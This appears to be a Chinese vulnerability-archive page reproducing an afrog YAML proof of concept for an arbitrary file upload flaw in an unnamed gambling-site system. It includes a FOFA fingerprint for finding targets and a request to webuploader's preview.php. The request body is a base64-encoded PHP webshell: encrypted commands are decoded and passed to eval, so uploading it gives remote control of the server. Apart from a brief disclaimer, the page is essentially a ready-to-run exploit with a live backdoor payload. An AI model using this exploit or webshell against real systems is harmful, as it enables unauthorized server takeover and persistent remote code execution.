---
title: 'bocai-anyfile-upload: 某菠菜 任意文件上传漏洞（0day）'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 某菠菜
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bocai-anyfile-upload.yaml
biupoc_url: https://poc.biu.life/ti/mgIRV7lDsibX6x3EUn9gNEx9Gy9ElVa9svh19C4_ya1h8paNNH4KY2ZD0r8ch_rXh2PZh-VR1Cw8F1uNDD-zZBKazXlL7qvUKAhs73n61TrMRUW4IyAbdiB8LyPJ
references:
- https://www.ctfiot.com/78487.html
- https://cn-sec.com/archives/2495509.html
---

# bocai-anyfile-upload: 某菠菜 任意文件上传漏洞（0day）

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mgIRV7lDsibX6x3EUn9gNEx9Gy9ElVa9svh19C4_ya1h8paNNH4KY2ZD0r8ch_rXh2PZh-VR1Cw8F1uNDD-zZBKazXlL7qvUKAhs73n61TrMRUW4IyAbdiB8LyPJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：某菠菜
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

网络赌博是指通过互联网手段（非法赌博网站、博彩App、微信群等）进行的赌博活动。由于网络赌博不合法，资金不受法律保护，有很多“出老千”的行为，很多人被骗后往往不敢报警，导致家破人亡，所以打击赌博，刻不容缓。某菠菜系统系统存在任意文件上传漏洞，攻击者通过漏洞可以上传木马文件，导致服务器失陷。fofa: body="main.e5ee9b2df05fc2d310734b11cc8c911e.css"

## PoC

```yaml
id: bocai-anyfile-upload

info:
  name: 某菠菜 任意文件上传漏洞（0day）
  author: daffainfo
  severity: critical
  verified: false
  description: |
    网络赌博是指通过互联网手段（非法赌博网站、博彩App、微信群等）进行的赌博活动。由于网络赌博不合法，资金不受法律保护，有很多“出老千”的行为，很多人被骗后往往不敢报警，导致家破人亡，所以打击赌博，刻不容缓。某菠菜系统系统存在任意文件上传漏洞，攻击者通过漏洞可以上传木马文件，导致服务器失陷。
    fofa: body="main.e5ee9b2df05fc2d310734b11cc8c911e.css"
  reference:
    - https://mp.weixin.qq.com/s/q7rSG_sAMmbd5o6m532arg
  tags: bocai,anyfileupload
  created: 2025/08/15

rules:
  r0:
    request:
      method: POST
      path: //statics/admin/webuploader/0.1.5/server/preview.php
      headers:
        Dnt: 1
        Sec-Fetch-Dest: document
        Sec-Fetch-Mode: navigate
        Sec-Fetch-Site: none
        Sec-Fetch-User: ?1
        If-Modified-Since: Mon, 05 Sep 2022 01:19:50 GMT
        If-None-Match: "63154eb6-273"
        Te: trailers
      body: |
        data:image/php;base64,PD9waHAKQGVycm9yX3JlcG9ydGluZygwKTsKc2Vzc2lvbl9zdGFydCgpOwogICAgJGtleT0iZTQ1ZTMyOWZlYjVkOTI1YiI7IAoJJF9TRVNTSU9OWydrJ109JGtleTsKCSRwb3N0PWZpbGVfZ2V0X2NvbnRlbnRzKCJwaHA6Ly9pbnB1dCIpOwoJaWYoIWV4dGVuc2lvbl9sb2FkZWQoJ29wZW5zc2wnKSkKCXsKCQkkdD0iYmFzZTY0XyIuImRlY29kZSI7CgkJJHBvc3Q9JHQoJHBvc3QuIiIpOwoJCQoJCWZvcigkaT0wOyRpPHN0cmxlbigkcG9zdCk7JGkrKykgewogICAgCQkJICRwb3N0WyRpXSA9ICRwb3N0WyRpXV4ka2V5WyRpKzEmMTVdOyAKICAgIAkJCX0KCX0KCWVsc2UKCXsKCQkkcG9zdD1vcGVuc3NsX2RlY3J5cHQoJHBvc3QsICJBRVMxMjgiLCAka2V5KTsKCX0KICAgICRhcnI9ZXhwbG9kZSgnfCcsJHBvc3QpOwogICAgJGZ1bmM9JGFyclswXTsKICAgICRwYXJhbXM9JGFyclsxXTsKCWNsYXNzIEN7cHVibGljIGZ1bmN0aW9uIF9faW52b2tlKCRwKSB7ZXZhbCgkcC4iIik7fX0KICAgIEBjYWxsX3VzZXJfZnVuYyhuZXcgQygpLCRwYXJhbXMpOwo/Pg==
    expression: response.status == 200 && "webuploader/0.1.5/server/(.*).php".bmatches(response.body) && response.body.bcontains(b'"id"')
expression: r0()
```

独立文件：[`pocs/2025/2025_bocai-anyfile-upload-某菠菜-任意文件上传漏洞-0day.yaml`](../../pocs/2025/2025_bocai-anyfile-upload-某菠菜-任意文件上传漏洞-0day.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bocai-anyfile-upload.yaml
- https://www.ctfiot.com/78487.html
- https://cn-sec.com/archives/2495509.html
